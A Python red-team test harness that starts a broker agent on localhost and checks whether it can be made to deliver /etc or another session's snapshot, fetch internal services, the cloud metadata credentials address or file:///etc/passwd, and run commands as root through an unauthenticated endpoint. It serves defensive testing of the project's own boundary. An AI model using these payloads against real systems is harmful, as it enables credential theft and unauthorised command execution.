#!/usr/bin/env python3
"""Red-team probe against the v3 broker boundary.

Each case is an attack a caller inside the trust boundary might try; a case that
"succeeds" is a finding. The harness records what happened either way.
"""
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.request

REPO = os.environ.get("REPO", "/home/boxd/egress/repo/boxd-egress-testbed")
AGENT = "http://127.0.0.1:8091"
TOKEN = "red-token-1"
STATE = "/var/lib/sdn"


def call(method, path, body=None, token=TOKEN, timeout=20):
    req = urllib.request.Request(AGENT + path, method=method,
                                 data=json.dumps(body).encode() if body is not None else None,
                                 headers={"Content-Type": "application/json"} if body is not None else {})
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode(errors="replace"))
    except urllib.error.HTTPError as e:
        return e.code, {"error": e.read().decode()[:200]}
    except Exception as e:  # noqa: BLE001
        return 0, {"error": str(e)[:200]}


def main():
    res = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "cases": []}

    def record(name, attack, success, evidence=""):
        res["cases"].append({"name": name, "attack": attack, "exploited": bool(success), "evidence": str(evidence)[:300]})
        print(f"{'EXPLOITED' if success else 'blocked  '} {name}: {attack}", flush=True)

    subprocess.run(["pkill", "-f", "sdnbin --mode agent"], capture_output=True)
    time.sleep(0.3)
    env = os.environ.copy()
    env["SDN_AUTH_TOKEN"] = TOKEN
    agent = subprocess.Popen([os.path.join(REPO, "sdn", "sdnbin"), "--mode", "agent", "--node", "egress-a",
                              "--listen", "0.0.0.0:8091", "--repo", REPO], env=env,
                             stdout=open("/tmp/sdn_v3_redteam_agent.log", "w"), stderr=subprocess.STDOUT)
    time.sleep(0.8)

    # 1. deliver an arbitrary host directory as a "snapshot"
    code, g = call("POST", "/grants", {"tenant": "acme", "session": "r1", "phase": "deliver",
                                       "operation": "deliver_snapshot", "audience": "alice", "ttl_seconds": 60, "max_uses": 1})
    code, r = call("POST", "/deliver", {"session": "r1", "grant_id": g["grant_id"], "recipient": "alice", "snapshot_dir": "/etc"})
    record("deliver_arbitrary_host_dir", "deliver /etc as the session snapshot",
           "path" in r or "sha256" in r, r)

    # 2. deliver another session's snapshot
    os.makedirs(os.path.join(STATE, "sessions", "sdn-other", "snapshot"), exist_ok=True)
    open(os.path.join(STATE, "sessions", "sdn-other", "snapshot", "secret.txt"), "w").write("other-session")
    code, g = call("POST", "/grants", {"tenant": "acme", "session": "r1", "phase": "deliver",
                                       "operation": "deliver_snapshot", "audience": "alice", "ttl_seconds": 60, "max_uses": 1})
    code, r = call("POST", "/deliver", {"session": "r1", "grant_id": g["grant_id"], "recipient": "alice",
                                        "snapshot_dir": os.path.join(STATE, "sessions", "sdn-other", "snapshot")})
    record("deliver_other_session_snapshot", "deliver another session's snapshot directory", "path" in r, r)

    # 2b. SSRF: make the broker fetch an unauthenticated local HTTP service
    import http.server, threading
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            body = b"internal-only-data"
            self.send_response(200); self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
        def log_message(self, *a):
            pass
    srv = http.server.HTTPServer(("127.0.0.1", 9999), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    code, g = call("POST", "/grants", {"tenant": "acme", "session": "r1", "phase": "prepare",
                                       "operation": "fetch_manifest_item", "resource": "s1", "ttl_seconds": 60, "max_uses": 1})
    code, r = call("POST", "/prepare", {"session": "r1", "grant_id": g["grant_id"],
                                        "item": {"id": "s1", "url": "http://127.0.0.1:9999/internal"}})
    record("prepare_ssrf_local_service", "prepare fetches an unauthenticated local service", "path" in r, r)
    srv.shutdown()

    # 3. SSRF: make the broker fetch the agent's own API
    code, g = call("POST", "/grants", {"tenant": "acme", "session": "r1", "phase": "prepare",
                                       "operation": "fetch_manifest_item", "resource": "x", "ttl_seconds": 60, "max_uses": 1})
    code, r = call("POST", "/prepare", {"session": "r1", "grant_id": g["grant_id"],
                                        "item": {"id": "x", "url": "http://127.0.0.1:8091/status"}})
    record("prepare_ssrf_agent_api", "prepare fetches the agent's own /status (no token needed)", "path" in r, r)
    if "path" in r:
        try:
            res["ssrf_leak"] = open(r["path"]).read()[:200]
        except Exception:
            pass

    # 4. SSRF to a URL outside the manifest that serves arbitrary content
    code, g = call("POST", "/grants", {"tenant": "acme", "session": "r1", "phase": "prepare",
                                       "operation": "fetch_manifest_item", "resource": "y", "ttl_seconds": 60, "max_uses": 1})
    code, r = call("POST", "/prepare", {"session": "r1", "grant_id": g["grant_id"],
                                        "item": {"id": "y", "url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}})
    record("prepare_ssrf_metadata", "prepare fetches the cloud metadata address", "path" in r, r)

    # 5. SSRF to file:// or gopher:// style schemes
    code, g = call("POST", "/grants", {"tenant": "acme", "session": "r1", "phase": "prepare",
                                       "operation": "fetch_manifest_item", "resource": "z", "ttl_seconds": 60, "max_uses": 1})
    code, r = call("POST", "/prepare", {"session": "r1", "grant_id": g["grant_id"],
                                        "item": {"id": "z", "url": "file:///etc/passwd"}})
    record("prepare_file_scheme", "prepare with file:// URL", "path" in r, r)

    agent.terminate()

    # 6. dev-mode API: /nsrun runs a command as root when no token is configured
    env2 = os.environ.copy()
    env2.pop("SDN_AUTH_TOKEN", None)
    agent2 = subprocess.Popen([os.path.join(REPO, "sdn", "sdnbin"), "--mode", "agent", "--node", "egress-a",
                               "--listen", "0.0.0.0:8091", "--repo", REPO], env=env2,
                              stdout=open("/tmp/sdn_v3_redteam_agent2.log", "w"), stderr=subprocess.STDOUT)
    time.sleep(0.8)
    code, r = call("POST", "/nsrun", {"netns": "none", "argv": ["id"]}, token=None)
    record("open_mode_nsrun_root", "no token: POST /nsrun runs argv as root", "uid=0" in str(r.get("out", "")), r)
    agent2.terminate()

    res["findings"] = [c["name"] for c in res["cases"] if c["exploited"]]
    res["exploited"] = len(res["findings"])
    res["total"] = len(res["cases"])
    with open(os.path.join(REPO, "results", "sdn_v3_redteam.json"), "w") as f:
        json.dump(res, f, indent=2)
    print(f"\n{res['exploited']}/{res['total']} attacks succeeded: {res['findings']}")
    sys.exit(0 if res["exploited"] == 0 else 1)


if __name__ == "__main__":
    main()
